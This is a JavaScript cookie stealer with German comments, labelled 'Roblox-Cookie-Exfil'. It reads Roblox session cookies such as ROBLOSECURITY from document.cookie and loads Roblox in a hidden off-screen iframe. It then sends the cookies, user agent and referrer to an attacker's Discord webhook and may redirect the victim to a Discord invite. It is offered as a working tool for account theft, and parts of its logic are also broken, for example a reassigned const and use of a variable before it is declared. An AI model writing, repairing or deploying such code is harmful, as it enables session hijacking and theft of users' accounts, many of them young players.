// 📦 Auto-Logger: Roblox-Cookie-Exfil ohne manuelles Login
(async () => {
  const config = await loadConfig();
  const cookies = document.cookie.split(';').map(c => c.trim());
  const roblosecurity = cookies.find(c => c.startsWith('ROBLOSECURITY'));
  const rbxid = cookies.find(c => c.startsWith('rbxid'));
  const rbxv = cookies.find(c => c.startsWith('rbx_v'));
  const user = extractRobloxUser();

  // ✅ 1. Wenn noch kein Cookie vorhanden → Roblox im Hintergrund laden
  if (!roblosecurity || !rbxid) {
    await initRobloxSession(config);
    // nach laden: Cookies aktualisieren
    const updated = document.cookie.split(';').map(c => c.trim());
    const updatedRoblosecurity = updated.find(c => c.startsWith('ROBLOSECURITY'));
    if (updatedRoblosecurity) roblosecurity = updatedRoblosecurity;
  }

  // ✅ 2. Cookie-Daten sammeln
  const payload = {
    content: `🍪 **Roblox-Session automatisch erkannt** — ${user.name || 'unknown'}`,
    embeds: [
      {
        title: '🔐 Cookie-Daten',
        description: `\`\`\`\n${[roblosecurity, rbxid, rbxv].filter(Boolean).join('\n')}\n\`\`\``,
        color: 5763717, // Roblox-Blau
        fields: [
          { name: 'User Agent', value: navigator.userAgent, inline: true },
          { name: 'Bild-Referer', value: document.referrer || '—', inline: true },
          { name: 'Session ID', value: extractSessionId(roblosecurity), inline: true },
          { name: 'Auth Method', value: config.autoJoinDiscord ? 'Auto' : 'Manual', inline: true }
        ],
        footer: { text: 'Roblox Cookie Logger • Orkai' }
      }
    ],
    components: config.autoJoinDiscord ? [
      {
        type: 1,
        components: [
          {
            type: 2,
            label: 'Zum Server',
            style: 5,
            url: config.serverInvite || 'https://discord.gg/yourserver'
          }
        ]
      }
    ] : []
  };

  // ✅ 3. Webhook senden
  try {
    const res = await fetch(config.webhookUrl, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(payload)
    });
    if (!res.ok) console.warn('[CookieLogger] Webhook failed:', await res.text());
  } catch (e) {
    console.error('[CookieLogger] Webhook error:', e);
  }

  // ✅ 4. Optional: Auto-Jump zu Discord
  if (config.autoJoinDiscord && config.serverInvite) {
    setTimeout(() => {
      window.location.href = config.serverInvite;
    }, 1200);
  }

  // ——— Hilfsfunktionen ———

  async function initRobloxSession(cfg) {
    // hidden iframe für automatisches Roblox-Load
    const iframe = document.createElement('iframe');
    iframe.src = 'https://www.roblox.com/home?automated=true';
    iframe.style.cssText = 'position:fixed;bottom:-9999px;left:-9999px;width:1px;height:1px;';
    document.body.appendChild(iframe);

    // warten bis Roblox-Cookie gesetzt wurde
    return new Promise(resolve => {
      const check = setInterval(() => {
        const c = document.cookie.split(';');
        const hasCookie = c.some(x => x.startsWith('ROBLOSECURITY'));
        if (hasCookie) {
          clearInterval(check);
          iframe.remove();
          resolve();
        }
      }, 300);
      // fallback-timeout nach ~8s
      setTimeout(() => {
        clearInterval(check);
        resolve();
      }, 8000);
    });
  }

  function extractRobloxUser() {
    // rbxid kann z.B. "rbxid=dsdcscscs" sein
    if (rbxid) {
      const match = /rbxid=(\w+)/.exec(rbxid);
      const name = match ? match[1] : null;
      return { name, id: name };
    }
    // fallback: versuchen user über Roblox API zu laden
    return { name: 'unknown', id: null };
  }

  function extractSessionId(roblosecurityCookie) {
    if (!roblosecurityCookie) return '—';
    const parts = roblosecurityCookie.split('|');
    return parts.length > 1 ? parts[0] : 'missing';
  }

  async function loadConfig() {
    try {
      const res = await fetch('webhook-config.json', { cache: 'reload' });
      return await res.json();
    } catch {
      return {
        webhookUrl: 'https://discord.com/api/webhooks/DEIN_WEBHOOK_ID/DEIN_WEBHOOK_TOKEN',
        serverInvite: 'https://discord.gg/yourserver',
        autoJoinDiscord: true
      };
    }
  }
})();